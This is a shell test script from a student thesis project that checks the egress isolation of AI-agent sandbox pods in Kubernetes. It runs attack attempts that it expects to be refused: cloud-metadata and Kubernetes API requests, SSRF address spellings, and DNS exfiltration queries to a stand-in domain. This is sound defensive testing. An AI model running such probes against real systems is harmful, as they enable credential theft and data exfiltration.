#!/bin/sh
# Copyright 2026 Pablo Pérez. SPDX-License-Identifier: Apache-2.0
# Part of Atalaya, developed as the Trabajo Fin de Estudios of the Grado en Ingeniería
# Informática at UNIR (Universidad Internacional de La Rioja). Author: Pablo Pérez.
# Egress attacks, run INSIDE a sandbox pod. One line per check; exits non-zero if any fails.
#
#   kubectl exec -i <pod> -- env KUBE_API_IP=... sh -s -- <profile> <provider> < checks.sh
#
# Profiles:
#   session     a pod claimed by an active session whose agent an AgentPolicy is bound to
#   unselected  a pod claimed by an active session whose agent no AgentPolicy is bound to
#   unclaimed   a warm-pool pod that no session has claimed
#   raw         a pod claimed by an active session whose image runs as root: it must not
#               hold CAP_NET_RAW (the sandbox template drops it), so no raw socket can be
#               opened, and the ICMP attacks are repeated as root
#
# Providers (the network provider the operator runs with):
#   standard    NetworkPolicy + egress proxy; the sandbox has no DNS
#   cilium      Cilium policies on the node; no proxy; DNS only for the allowed names
#
# Expectations:
#   ok        the request succeeds
#   denied    the egress proxy answers 403 (the request reached the proxy and was refused)
#   blocked   the request never gets anywhere (dropped by the network, or no name to go to)
#   refused   a DNS query is answered REFUSED (Cilium's DNS proxy: the name is not allowed)
#   nxdomain  a DNS query is answered NXDOMAIN (it was forwarded: the name was allowed)
#   noroute   the attempt fails at once with "network unreachable": the sandbox has no
#             route for that address family, so nothing was sent at all. Stricter than
#             blocked (a timeout does not pass): it is what a single-stack cluster gives
#             for IPv6, and it says nothing about what the network policy would do
#   info      not an expectation: the outcome is printed and never counts
profile=${1:-session}
provider=${2:-standard}
pass=0
fail=0

check() { # name, expectation, command...
  name=$1; want=$2; shift 2
  out=$("$@" 2>&1); rc=$?
  shown=$(echo "$out" | tail -1)
  case "$want" in
    ok)       [ $rc -eq 0 ] && verdict=PASS || verdict=FAIL ;;
    denied)   if [ $rc -ne 0 ] && echo "$out" | grep -q 403; then verdict=PASS; else verdict=FAIL; fi ;;
    blocked)  [ $rc -ne 0 ] && verdict=PASS || verdict=FAIL ;;
    refused)  if echo "$out" | grep -q REFUSED; then verdict=PASS; else verdict=FAIL; fi ;;
    nxdomain) if echo "$out" | grep -q NXDOMAIN; then verdict=PASS; else verdict=FAIL; fi ;;
    noroute)  if [ $rc -ne 0 ] && echo "$out" | grep -qiE 'unreachable|no route to'; then
                verdict=PASS; shown=$(echo "$out" | grep -iE 'unreachable|no route to' | head -1)
              else verdict=FAIL; fi ;;
    info)     if [ $rc -eq 0 ]; then verdict=INFO; shown="answered: $shown"; else verdict=INFO; shown="no answer: $shown"; fi ;;
  esac
  case $verdict in PASS) pass=$((pass + 1)) ;; FAIL) fail=$((fail + 1)) ;; esac
  printf '%s  %-46s want=%-8s rc=%-3s %s\n' "$verdict" "$name" "$want" "$rc" "$(echo "$shown" | cut -c1-80)"
}

C="curl -sS -o /dev/null -w %{http_code} --fail --connect-timeout 4 --max-time 8"
D="$C --noproxy *"   # direct: ignore the proxy variables
set -f                # keep the "*" above literal
# P forces the proxy even for destinations that NO_PROXY would send direct (loopback
# spellings, cluster names): the point is to see the proxy itself refuse them.
P() { $C --noproxy '' "$@"; }
N="nslookup -timeout=3"

# DNS exfiltration: data encoded in the labels of a name, towards a domain the policy
# allows by wildcard (*.wikipedia.org) and towards one it does not. $EXFIL_RUN makes the
# names of this run unique, so that the logs can be searched for them.
run=${EXFIL_RUN:-r0}
long=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa   # 63 characters: the longest label
exfil_allowed="$long.$long.x$run.wikipedia.org"
exfil_denied="$long.$long.x$run.exfil-atalaya.net"

# --- ICMP and IPv6 (objective O3) -------------------------------------------------------
# Neither goes through a proxy or has a port, so both providers are asked the same thing:
# does anything other than the TCP and UDP the policy names get out of the sandbox?
PING="ping -c 1 -W 2"
PING6="ping6 -c 1 -W 2"
# Verbose, so that the reason of a failed connection ("Network is unreachable") can be told
# from a timeout.
D6="curl -sS -v -o /dev/null --noproxy * --connect-timeout 4 --max-time 8"
ifc=$(ip -o link 2>/dev/null | awk -F': ' '$2 !~ /^lo/ { sub(/@.*/, "", $2); print $2; exit }')
ifc=${ifc:-eth0}
own6=$(ip -6 addr 2>/dev/null | awk '/inet6/ { sub(/\/.*/, "", $2); print $2 }')
# IPv6 beyond the loopback and the link-local address every interface gives itself: a
# global (or unique-local) address, or a default route. Without them the cluster is
# single-stack, and an IPv6 attempt cannot leave the sandbox's own network stack.
v6_addr=$(echo "$own6" | grep -v -e '^::1$' -e '^fe80:' | head -1)
# (gVisor's "ip -6 route" lists the IPv4 routes too: only a default route with an IPv6
# next hop, or none, counts.)
v6_route=$(ip -6 route 2>/dev/null | grep -cE '^default( via [0-9a-f]*:| dev)|^::/0')
if [ -z "$v6_addr" ] && [ "${v6_route:-0}" = 0 ]; then v6=noroute; else v6=blocked; fi
# An allowed name is allowed over IPv6 too, where IPv6 is routed.
if [ $v6 = noroute ]; then v6_allowed=noroute; else v6_allowed=ok; fi
cap_eff=$(sed -n 's/^CapEff:[[:space:]]*//p' /proc/self/status)
net_raw=$(( (0x${cap_eff:-0} >> 13) & 1 ))   # CAP_NET_RAW is capability 13

# Who answers an echo sent to a link-local multicast group, other than the sandbox
# itself? On a shared link (a bridge) the node and the other pods would, whatever the
# NetworkPolicy says about IPv4.
ll_foreign() { # group
  ll_out=$(ping6 -c 2 -W 2 "$1%$ifc" 2>&1)
  foreign=""
  for a in $(echo "$ll_out" | sed -n 's/.*bytes from \([0-9a-f:]*\):.*/\1/p' | sort -u); do
    case " $(echo $own6) " in *" $a "*) ;; *) foreign="$foreign $a" ;; esac
  done
  if [ -n "$foreign" ]; then echo "answered by:$foreign"; return 1; fi
  echo "$(echo "$ll_out" | grep -c 'bytes from') answer(s), none from another host"
}

icmp_checks() {
  # Control: an echo inside the sandbox works, so the failures below are the network's
  # doing and not a ping that could not even open its socket. If this one fails, the ICMP
  # attacks were not really attempted.
  check "ICMP echo inside the sandbox (control)"  ok      $PING 127.0.0.1
  check "ICMP echo to a public address"           blocked $PING 1.1.1.1
  check "ICMP echo, large payload (a tunnel)"     blocked $PING -s 1400 8.8.8.8
  check "ICMP echo to the cloud metadata address" blocked $PING 169.254.169.254
  check "ICMP echo to the node"                   blocked $PING "$NODE_IP"
  check "ICMP echo to a platform pod (not open)"  blocked $PING "$OTHER_POD_IP"
  check "ICMP echo to another agent's sandbox"    blocked $PING "$PEER_POD_IP"
  # A pod the policy does open, by TCP port. An echo to it would stay inside the platform;
  # whether a NetworkPolicy with ports lets ICMP through is up to the CNI.
  check "ICMP echo to a pod opened by TCP port"   info    $PING "$OPEN_POD_IP"
}

icmp6_checks() {
  check "ICMPv6 echo inside the sandbox (control)" ok     $PING6 ::1
  check "ICMPv6 echo to a global address"         $v6     $PING6 2606:4700:4700::1111
  check "link-local all-nodes: only self answers" ok      ll_foreign ff02::1
  check "link-local all-routers: nobody answers"  ok      ll_foreign ff02::2
}

ipv6_checks() {
  icmp6_checks
  check "global IPv6 address, TCP"                $v6     $D6 "http://[2606:4700:4700::1111]/"
  check "global IPv6 address, DNS over UDP"       $v6     $N example.com 2606:4700:4700::1111
  check "unique-local IPv6 address (fd00::/8)"    $v6     $D6 "http://[fd00::1]/"
  check "IPv6 cloud metadata (fd00:ec2::254)"     $v6     $D6 "http://[fd00:ec2::254]/latest/meta-data/"
  check "NAT64 prefix to the metadata address"    $v6     $D6 "http://[64:ff9b::a9fe:a9fe]/latest/meta-data/"
  # An IPv4-mapped IPv6 address is an IPv6 socket that sends IPv4 packets: the policy
  # must treat it as the IPv4 destination it is.
  check "IPv4-mapped public address, direct"      blocked $D "http://[::ffff:1.1.1.1]/"
  check "IPv4-mapped cloud metadata, direct"      blocked $D "http://[::ffff:169.254.169.254]/latest/meta-data/"
  check "IPv4-mapped kube API, direct"            blocked $D -k "https://[::ffff:$KUBE_API_IP]/"
  check "IPv4-mapped node address, direct"        blocked $D -k "https://[::ffff:$NODE_IP]:10250/healthz"
  check "IPv4-mapped platform Service, direct"    blocked $D "http://[::ffff:$OTHER_SERVICE_IP]:8080/healthz"
}

echo "# profile: $profile  provider: $provider  proxy: ${HTTPS_PROXY:-<unset>}"
echo "# uid: $(id -u)  CapEff: ${cap_eff:-?}  ICMP sockets: $([ "$net_raw" = 1 ] && echo raw '(CAP_NET_RAW)' || echo 'datagram only (no CAP_NET_RAW)')"
echo "# IPv6: interface $ifc, addresses: $(echo $own6)  default route: $([ "${v6_route:-0}" = 0 ] && echo no || echo yes)  =>  $([ $v6 = noroute ] && echo 'single-stack: IPv6 attempts must fail with "network unreachable"' || echo 'IPv6 is routed: IPv6 attempts must be blocked')"
check "no Kubernetes API token in the sandbox"  ok      sh -c '[ ! -e /var/run/secrets/kubernetes.io/serviceaccount/token ]'

if [ "$profile" = raw ]; then
  # The same for both providers: only what raw sockets add.
  # The sandbox template drops CAP_NET_RAW (and gVisor takes it away by itself): root
  # or not, there are no raw sockets to forge packets with, and the echoes below go
  # through datagram ICMP sockets.
  check "root, yet no CAP_NET_RAW"                ok      [ "$(id -u)" = 0 -a "$net_raw" = 0 ]
  check "a raw socket cannot be opened"           blocked sh -c 'arping -c 1 -w 1 -I '"$ifc"' 169.254.1.1'
  icmp_checks
  icmp6_checks
  echo "# $profile ($provider): $pass passed, $fail failed"
  [ $fail -eq 0 ]
  exit
fi

if [ "$provider" = standard ]; then
check "proxy variables set (both cases)"        ok      sh -c '[ -n "$HTTPS_PROXY" ] && [ "$HTTPS_PROXY" = "$https_proxy" ] && [ "$HTTP_PROXY" = "$http_proxy" ] && [ "$HTTPS_PROXY" = "$http_proxy" ] && [ -n "$NO_PROXY" ]'
case "$profile" in
session)
  # --- what the AgentPolicy allows ---
  check "allowed host, https"                   ok      $C https://example.com
  check "allowed host, plain http"              ok      $C http://example.com
  check "allowed wildcard subdomain"            ok      $C https://es.wikipedia.org
  # Local name resolution (an edited /etc/hosts) must not change where the proxy connects.
  check "spoofed local resolution via proxy"    ok      $C --resolve example.com:443:1.1.1.1 https://example.com

  # --- refused by the proxy ---
  check "host not in the policy"                denied  $C https://github.com
  check "wildcard does not cover the apex"      denied  $C https://wikipedia.org
  check "look-alike suffix of an allowed host"  denied  $C https://example.com.evil.test
  check "IP literal via proxy"                  denied  $C https://1.1.1.1
  check "decimal IP via proxy (127.0.0.1)"      denied  P http://2130706433/
  check "IPv6 loopback literal via proxy"       denied  P http://[::1]/
  check "CONNECT to a chosen IP"                denied  $C --connect-to example.com:443:1.1.1.1:443 https://example.com
  check "allowed name resolving to 127.0.0.1"   denied  $C http://localtest.me
  check "allowed name resolving to the cluster" denied  P -k https://kubernetes.default.svc.cluster.local
  check "kube API by IP via proxy"              denied  $C -k "https://$KUBE_API_IP"
  check "cloud metadata via proxy"              denied  $C http://169.254.169.254/latest/meta-data/
  check "proxy's own address via proxy"         denied  $C -x "$HTTPS_PROXY" "$HTTPS_PROXY/metrics"
  check "port 22 via proxy"                     denied  $C --proxytunnel -x "$HTTPS_PROXY" http://example.com:22
  check "port in the policy, above the ceiling" denied  $C https://example.com:8443
  check "host in the policy, denied by ceiling" denied  $C https://example.org

  # --- dropped by the NetworkPolicy ---
  check "direct https, bypassing the proxy"     blocked $D https://example.com
  check "direct to a public IP"                 blocked $D https://1.1.1.1
  check "spoofed local resolution, direct"      blocked $D --resolve example.com:443:1.1.1.1 https://example.com
  check "cloud metadata, direct"                blocked $D http://169.254.169.254/latest/meta-data/
  check "kube API, direct"                      blocked $D -k "https://$KUBE_API_IP"
  check "cluster DNS"                           blocked $N example.com "$KUBE_DNS_IP"
  check "public DNS (UDP 53)"                   blocked $N example.com 8.8.8.8
  check "public DNS (TCP 53)"                   blocked sh -c 'nc -w 3 8.8.8.8 53 </dev/null'
  check "service of the platform namespace"     blocked $D "http://$OTHER_SERVICE_IP:8080/healthz"
  check "proxy's metrics port"                  blocked $D "http://$PROXY_POD_IP:9090/metrics"
  check "node address"                          blocked $D -k "https://$NODE_IP:10250/healthz"

  # --- DNS exfiltration ---
  # The sandbox has no DNS at all: no query leaves it, whatever the name.
  check "DNS exfiltration, allowed domain"      blocked $N "$exfil_allowed" "$KUBE_DNS_IP"
  check "DNS exfiltration, other domain"        blocked $N "$exfil_denied" "$KUBE_DNS_IP"
  check "DNS exfiltration, TXT query"           blocked $N -type=txt "$exfil_denied" "$KUBE_DNS_IP"
  i=0; leaked=0
  while [ $i -lt 20 ]; do
    nslookup -timeout=1 -retry=1 "chunk$i.x$run.exfil-atalaya.net" "$KUBE_DNS_IP" >/dev/null 2>&1 && leaked=$((leaked + 1)); i=$((i + 1))
  done
  check "DNS exfiltration, 20 short queries"    ok      [ $leaked -eq 0 ]
  # What is left is the proxy's own resolver: a name under an allowed wildcard is resolved
  # by the proxy before it connects, so its labels do reach the DNS of that domain. The
  # proxy refuses the request (the name does not exist) and logs it with the session.
  check "name with data, allowed wildcard"      denied  $C "https://$exfil_allowed"
  check "name with data, other domain"          denied  $C "https://$exfil_denied"

  # --- ICMP ---
  icmp_checks

  # --- IPv6 ---
  ipv6_checks
  check "AAAA query to the cluster DNS"         blocked $N -type=aaaa example.com "$KUBE_DNS_IP"
  # Through the proxy, every spelling of an address is an IP literal, and refused.
  check "global IPv6 literal via proxy"         denied  P "http://[2606:4700:4700::1111]/"
  check "IPv4-mapped loopback via proxy"        denied  P "http://[::ffff:127.0.0.1]/"
  check "IPv4-mapped metadata via proxy"        denied  P "http://[::ffff:169.254.169.254]/latest/meta-data/"
  check "IPv4-mapped metadata, hex, via proxy"  denied  P "http://[::ffff:a9fe:a9fe]/latest/meta-data/"
  check "NAT64 metadata via proxy"              denied  P "http://[64:ff9b::a9fe:a9fe]/latest/meta-data/"
  check "IPv6 cloud metadata via proxy"         denied  P "http://[fd00:ec2::254]/latest/meta-data/"
  check "link-local literal via proxy"          denied  P "http://[fe80::1]/"
  ;;
unselected|unclaimed)
  # The same request that works for the selected session must be refused here.
  check "allowed-elsewhere host, https"         denied  $C https://example.com
  check "allowed-elsewhere host, plain http"    denied  $C http://example.com
  check "direct https, bypassing the proxy"     blocked $D https://example.com
  ;;
*)
  echo "unknown profile $profile"; exit 2 ;;
esac

else # ----------------------------------------------------------------- provider: cilium
check "no proxy variables, gateway address set" ok      sh -c '[ -z "$HTTPS_PROXY$HTTP_PROXY$https_proxy$http_proxy" ] && [ -n "$ATALAYA_GATEWAY_URL" ]'
check "names are asked as they are (ndots:1)"   ok      grep -q "ndots:1" /etc/resolv.conf
case "$profile" in
session)
  # --- what the AgentPolicy allows: straight from the sandbox, filtered on the node ---
  check "allowed host, https"                   ok      $C https://example.com
  check "allowed host, plain http"              ok      $C http://example.com
  check "allowed wildcard subdomain"            ok      $C https://es.wikipedia.org
  check "DNS for an allowed name"               ok      $N example.com

  # --- the name is not allowed: the DNS proxy refuses it, there is no address to go to ---
  check "host not in the policy"                blocked $C https://github.com
  check "host not in the policy (DNS answer)"   refused $N github.com
  check "wildcard does not cover the apex"      blocked $C https://wikipedia.org
  check "look-alike suffix of an allowed host"  blocked $C https://example.com.evil.test
  check "host in the policy, denied by ceiling" blocked $C https://example.org
  check "ceiling host (DNS answer)"             refused $N example.org

  # --- the address is not one an allowed name resolved to: dropped on the node ---
  check "IP literal"                            blocked $C https://1.1.1.1
  # A spoofed local resolution cannot choose the destination: 1.1.1.1 is not what Cilium
  # saw example.com resolve to. (With the standard provider the proxy resolves the name
  # itself and the request simply works.)
  check "spoofed local resolution"              blocked $C --resolve example.com:443:1.1.1.1 https://example.com
  check "connection to a chosen IP"             blocked $C --connect-to example.com:443:1.1.1.1:443 https://example.com
  check "cloud metadata"                        blocked $C http://169.254.169.254/latest/meta-data/
  check "kube API by IP"                        blocked $C -k "https://$KUBE_API_IP"
  check "node address"                          blocked $C -k "https://$NODE_IP:10250/healthz"
  check "service of the platform namespace"     blocked $C "http://$OTHER_SERVICE_IP:8080/healthz"
  # The egress proxy is not part of this provider: it must not be a way out either.
  check "egress proxy (Service)"                blocked $C -x "http://$PROXY_SERVICE_IP:3128" https://example.com
  check "egress proxy (pod)"                    blocked $C -x "http://$PROXY_POD_IP:3128" https://example.com
  check "proxy's metrics port"                  blocked $C "http://$PROXY_POD_IP:9090/metrics"

  # --- allowed names that resolve where nothing may go ---
  # 127.0.0.1 is the sandbox itself: the connection never leaves the pod.
  check "decimal IP (127.0.0.1)"                blocked $C http://2130706433/
  check "IPv6 loopback literal"                 blocked $C http://[::1]/
  check "allowed name resolving to 127.0.0.1"   blocked $C http://localtest.me
  check "allowed name resolving to the cluster" blocked $C -k https://kubernetes.default.svc.cluster.local

  # --- ports ---
  check "port 22 on an allowed host"            blocked $C http://example.com:22
  check "port in the policy, above the ceiling" blocked $C https://example.com:8443

  # --- DNS servers ---
  check "public DNS (UDP 53)"                   blocked $N example.com 8.8.8.8
  check "public DNS (TCP 53)"                   blocked sh -c 'nc -w 3 8.8.8.8 53 </dev/null'

  # --- DNS exfiltration ---
  # Towards a domain that is not allowed, nothing leaves: the DNS proxy answers itself.
  check "DNS exfiltration, other domain"        refused $N "$exfil_denied"
  check "DNS exfiltration, TXT query"           refused $N -type=txt "$exfil_denied"
  i=0; leaked=0
  while [ $i -lt 20 ]; do
    $N "chunk$i.x$run.exfil-atalaya.net" 2>&1 | grep -q REFUSED || leaked=$((leaked + 1)); i=$((i + 1))
  done
  check "DNS exfiltration, 20 short queries"    ok      [ $leaked -eq 0 ]
  # Towards a domain allowed by wildcard the query IS forwarded (NXDOMAIN comes from the
  # domain's own servers): whoever runs an allowed wildcard domain can be sent data in
  # names. Cilium's DNS rules have no limits on length or rate; Hubble records each query.
  check "DNS exfiltration, allowed wildcard"    nxdomain $N "$exfil_allowed"

  # --- ICMP ---
  icmp_checks
  # The policy opens the addresses of an allowed name on its TCP ports, not the host.
  check "ICMP echo to an allowed host"          blocked $PING example.com

  # --- IPv6 ---
  ipv6_checks
  # The DNS proxy answers AAAA queries for the allowed names, and only for them. On a
  # single-stack cluster the address it gives leads nowhere.
  check "AAAA query for an allowed name"        ok      $N -type=aaaa example.com
  check "AAAA query for a name not allowed"     refused $N -type=aaaa github.com
  check "allowed host over IPv6 only"           $v6_allowed $D6 -6 https://example.com
  ;;
unselected)
  # No AgentPolicy is bound to the agent: it has no Cilium policy, hence no DNS and no way out.
  check "allowed-elsewhere host, https"         blocked $C https://example.com
  check "allowed-elsewhere host, plain http"    blocked $C http://example.com
  check "cluster DNS"                           blocked $N example.com "$KUBE_DNS_IP"
  check "direct to a public IP"                 blocked $C https://1.1.1.1
  ;;
unclaimed)
  # DIFFERENCE with the standard provider, on purpose visible here: the Cilium policy
  # belongs to the agent and selects every one of its sandboxes, so a warm sandbox that no
  # session has claimed can already reach the agent's allowed hosts (and nothing else).
  # The proxy of the standard provider refuses it (reason not-claimed).
  check "allowed host from an unclaimed sandbox" ok     $C https://example.com
  check "host not in the policy"                blocked $C https://github.com
  check "direct to a public IP"                 blocked $C https://1.1.1.1
  ;;
*)
  echo "unknown profile $profile"; exit 2 ;;
esac
fi

echo "# $profile ($provider): $pass passed, $fail failed"
[ $fail -eq 0 ]
